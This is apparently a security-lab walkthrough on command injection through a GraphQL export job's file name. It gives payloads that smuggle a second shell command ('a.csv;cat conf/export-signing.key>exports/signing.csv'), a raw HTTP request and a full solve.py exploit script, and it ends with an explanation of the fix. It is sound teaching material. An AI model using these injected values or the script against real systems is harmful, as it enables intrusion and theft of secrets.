# Walkthrough — Ops console GraphQL: an administrator's export job

**Accounts:** `marcus.chen` (Operator) and `dana.whitfield` (Administrator) · **APIs:** GraphQL
`http://127.0.0.1:8480/graphql`, REST `http://127.0.0.1:8480/api/v2` · **Worker:** `exportjobs-gql-01` (Alpine,
`/bin/sh` = BusyBox ash)

**Insane — the chain:**

| Step | Through | Needs | Gives |
|---|---|---|---|
| 1. Read the schema, call the export jobs | GraphQL introspection, `exportJobs` | the operator's key | the jobs' fields — and a refusal |
| 2. Copy the administrator's key | normal pages: sign in as `dana.whitfield`, **My account** | that account's password | an administrator's API key |
| 3. Run an export job | GraphQL `createExportJob` | the administrator's key | a job id and a status, nothing else |
| 4. Download the file | REST `GET /api/v2/exports/{file}` (another API) | the administrator's key | the file the job wrote |
| 5. Give the job a second command | GraphQL `createExportJob` (the key step) | a file name the checks accept | a file written by your command |
| 6. Download that file | REST `GET /api/v2/exports/{file}` | its name | the conf listing, then the signing key |

Techniques: **output redirection** (a second command's `>` writes into a folder another API serves) and **blind
injection** (the job itself only ever says `completed` or `failed`).

## 1. The schema, and a refusal

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # marcus.chen's key
   export NX=http://127.0.0.1:8480
   gql() {   # gql <key> <JSON body>
     curl -s -H "Authorization: Bearer $1" -H 'Content-Type: application/json' --data-binary "$2" "$NX/graphql"; echo
   }
   ```

2. Introspection is on for the console backend. Among the mutations:

   ```bash
   gql "$NEXAOPS_API_KEY" '{"query": "{ __type(name: \"Mutation\") { fields { name description } } }"}'
   ```

   `createExportJob` — "Export the access audit trail into the export folder. Answers with the job and its status;
   download the file from the Automation API. Administrators only." — and, on `Query`, `exportJobs`. The input
   type tells you what a job needs:

   ```bash
   gql "$NEXAOPS_API_KEY" '{"query": "{ __type(name: \"ExportJobInput\") { inputFields { name description } } }"}'
   ```

   `format` (an enum, `CSV` or `JSON`) and `fileName`, "Name of the file to write in the export folder, with the
   format's suffix (.csv or .json)."

3. Try them:

   ```bash
   gql "$NEXAOPS_API_KEY" '{"query": "{ exportJobs { id } }"}'
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" "$NX/api/v2/exports"; echo
   ```

   `Export jobs are an administrator feature.` from both APIs — GraphQL as an error on the field, REST as `403`.
   The Automation API reference (`/api/openapi.json`) lists `GET /v2/exports` and `GET /v2/exports/{file}` under
   *Administration*.

## 2. The administrator's key

4. The range has an administrator, `dana.whitfield` (same lab password). Sign in as that account in a private
   window, open **My account** and copy the key:

   ```bash
   export ADMIN_KEY=nxo_live_...              # dana.whitfield's key
   gql "$ADMIN_KEY" '{"query": "{ exportJobs { id format fileName status download } }"}'
   ```

   ```json
   {"id": "EXJ-3103", "format": "CSV", "fileName": "audit-2026-11.csv", "status": "completed",
    "download": "/api/v2/exports/audit-2026-11.csv"}
   ```

## 3. Run a job, and see how little it says

5. ```bash
   gql "$ADMIN_KEY" '{"query": "mutation($i: ExportJobInput!) { createExportJob(input: $i) { id status } }",
                      "variables": {"i": {"format": "CSV", "fileName": "audit-review.csv"}}}'
   curl -s -H "Authorization: Bearer $ADMIN_KEY" "$NX/api/v2/exports/audit-review.csv"
   ```

   `{"id": "EXJ-3104", "status": "completed"}` — and the download is the audit trail as CSV. Ask for anything
   else in the reply (`fileName`, `download`) and it comes back `null`: a job says *completed* or *failed*, nothing
   more.

6. Map the file name rules (a small helper keeps the quoting down):

   ```bash
   job() { gql "$ADMIN_KEY" "{\"query\": \"mutation(\$i: ExportJobInput!) { createExportJob(input: \$i) { id status } }\", \"variables\": {\"i\": {\"format\": \"CSV\", \"fileName\": \"$1\"}}}"; }
   job a.json            # fileName must end in .csv for a csv export.
   job /tmp/a.csv        # fileName is a name inside the export folder, not a path.
   job ../a.csv          # fileName is a name inside the export folder, not a path.
   ```

   The rules look at the end of the name and at where it points — not at what is in between.

7. Is the name handled by a shell? A command that fails tells you, in the only bit the job returns:

   ```bash
   job 'a.csv;cat conf/none>exports/x.csv'
   ```

   `"status": "failed"` — and `GET /api/v2/exports` now lists an empty `x.csv`. A shell created it: the export
   node runs `nxo-export csv > exports/<fileName>`, and the `;` started a second command whose own `>` opened a
   file in the export folder before `cat` failed.

## 4. Execute the objective

8. The job is blind, but the Automation API serves the export folder, so redirect into it. First the
   configuration folder:

   ```bash
   job 'a.csv;ls conf>exports/conf-listing.csv'
   curl -s -H "Authorization: Bearer $ADMIN_KEY" "$NX/api/v2/exports/conf-listing.csv"
   ```

   ```
   export-signing.key
   export.conf
   ```

9. Then the key:

   ```bash
   job 'a.csv;cat conf/export-signing.key>exports/signing.csv'
   curl -s -H "Authorization: Bearer $ADMIN_KEY" "$NX/api/v2/exports/signing.csv"
   ```

   `exs-4b0f7c2e91d35a8c6e1f0b27` — the export signing key (yours differs: it is rotated on every reset).

The same job as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"mutation($i: ExportJobInput!) { createExportJob(input: $i) { id status } }","variables":{"i":{"format":"CSV","fileName":"a.csv;cat conf/export-signing.key>exports/signing.csv"}}}
```

## Why it works

`createExportJob` hands `fileName` to `exportjobs-gql-01`, which runs
`sh scripts/nxo-export.sh csv > exports/{fileName}` with `/bin/sh -c`. The checks — the format's suffix, a
length, no leading `/`, no `..` — describe a file name, not shell syntax, and
`a.csv;cat conf/export-signing.key>exports/signing.csv` is a perfectly good `.csv` name to them. BusyBox ash sees
two commands: the export into `exports/a.csv`, then `cat` with its own redirection into the export folder. The
job cannot show output, so the output goes somewhere that can: a folder another API serves. The administrator
role is a barrier, not a fix — the schema shows the jobs to every key, and an administrator's key is one sign-in
away for anyone with the account.

## How completion is detected

The worker knows the signing key it generated at the last reset. The Academy marks the lab solved when a
download from the export folder (`exports.fetch`, behind `GET /api/v2/exports/{file}`) returns that key, in
vulnerable mode. Writing the key into the folder is not enough on its own; downloading it is.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset restores the jobs and files).
2. `job audit-secure.csv` still completes, and its download is the audit trail.
3. `job 'a.csv;ls conf>exports/conf-listing.csv'` now fails with `fileName may only contain letters, digits,
   dots, dashes and underscores, and end in .csv or .json (up to 80 characters).`, and no job runs.

## Why the fix works

```python
NAME_RE = re.compile(r"[A-Za-z0-9][A-Za-z0-9._-]{0,75}\.(csv|json)")

res = ctx.run(["sh", EXPORT_TOOL, fmt], timeout=15)        # execve(): no command line to break out of
fd, tmp = tempfile.mkstemp(dir=exports, prefix=".tmp-")
with os.fdopen(fd, "wb") as fh:
    fh.write(res.stdout.encode())                          # the agent writes the file itself
os.replace(tmp, exports / name)
```

The export tool runs from an argument vector and the agent writes its output, so the file name is only ever a
name in a folder — never text a shell reads. The allowlist says what a name *is*, so it cannot hold `;`, `>` or a
`/` either. Serving only the files the jobs created (by job id) instead of the whole folder would have taken the
blind command's way out away as well.

## Solution script

`solve.py` (Python 3, standard library only) does every step above: it signs in as both users, each with its own
cookie jar, copies both keys from My account, shows the operator's refusal, lists the jobs as the administrator,
runs a normal job and downloads it, lists the conf folder through a second command in a file name, and writes and
downloads the signing key the same way. Run it with `python3 solve.py --url http://127.0.0.1:8480`.

```python
#!/usr/bin/env python3
"""Lab 60 solution: an administrator's export job whose file name writes a second file.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and as the administrator dana.whitfield (each with its own cookie jar) and copies both API
keys from My account. The operator's key is refused by the ops console's export jobs; the administrator's key
creates them. createExportJob only answers with a job id and a status, but its fileName is pasted after the > of a
BusyBox ash command line: a ; starts a second command whose own > writes into the export folder, and the
Automation API serves that folder (GET /api/v2/exports/{file}). First the conf folder's listing, then the export
signing key. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
OPERATOR, ADMIN = "marcus.chen", "dana.whitfield"
CREATE = "mutation($i: ExportJobInput!) { createExportJob(input: $i) { id status } }"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser (a cookie jar per user) and copy the key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def graphql(base: str, key: str, query: str, variables: dict | None = None):
    """POST /graphql. Returns (data, first error message or None)."""
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    request = urllib.request.Request(f"{base}/graphql", data=body, method="POST",
                                     headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            reply = json.loads(response.read())
    except urllib.error.HTTPError as exc:
        reply = json.loads(exc.read() or b"{}")
    errors = reply.get("errors") or ([reply["error"]] if isinstance(reply.get("error"), dict) else [])
    return reply.get("data"), (errors[0].get("message") if errors else None)


def download(base: str, key: str, name: str):
    """GET /api/v2/exports/{file} (Automation API). Returns (status, text)."""
    request = urllib.request.Request(f"{base}/api/v2/exports/{urllib.parse.quote(name)}",
                                     headers={"Authorization": f"Bearer {key}"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")

    # 1. The export jobs are in the console's schema, but the operator's key is refused.
    operator = api_key(base, OPERATOR)
    print(f"[+] API key of {OPERATOR} copied from My account")
    _, refused = graphql(base, operator, "{ exportJobs { id } }")
    print(f"[+] exportJobs as the operator: {refused}")

    # 2. The administrator's key, from the administrator's own My account page.
    admin = api_key(base, ADMIN)
    print(f"[+] API key of {ADMIN} copied from My account")
    data, error = graphql(base, admin, "{ exportJobs { id fileName status download } }")
    if error:
        fail(f"exportJobs refused: {error}")
    jobs = data["exportJobs"]
    print(f"[+] {len(jobs)} export jobs, e.g. {jobs[-1]['id']} {jobs[-1]['fileName']} → {jobs[-1]['download']}")

    def export(file_name: str) -> dict:
        data, error = graphql(base, admin, CREATE, {"i": {"format": "CSV", "fileName": file_name}})
        if error:
            fail(f"export job refused: {error}")
        return data["createExportJob"]

    # 3. A normal job: only an id and a status come back; the file is on the Automation API.
    job = export("audit-review.csv")
    status, text = download(base, admin, "audit-review.csv")
    if status != 200:
        fail(f"download refused ({status}): {text[:200]}")
    print(f"[+] {job['id']} {job['status']}; GET /api/v2/exports/audit-review.csv → {text.splitlines()[0]!r} …")

    # 4. The file name follows a > in a shell command line: ; starts a second command with its own > .
    job = export("a.csv;ls conf>exports/conf-listing.csv")
    status, text = download(base, admin, "conf-listing.csv")
    if status != 200:
        fail(f"the second command wrote nothing ({job['id']} {job['status']}, download {status})")
    names = text.split()
    print(f"[+] {job['id']} {job['status']}; conf holds: {' '.join(names)}")
    key_file = next((name for name in names if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")

    # 5. Write the key file into the export folder and download it.
    job = export(f"a.csv;cat conf/{key_file}>exports/signing.csv")
    status, text = download(base, admin, "signing.csv")
    match = re.search(r"exs-[0-9a-f]{24}", text) if status == 200 else None
    if match is None:
        fail(f"no key in the export ({job['id']} {job['status']}, download {status}: {text[:120]!r})")
    print(f"[+] export signing key: {match.group(0)}")


if __name__ == "__main__":
    main()
```
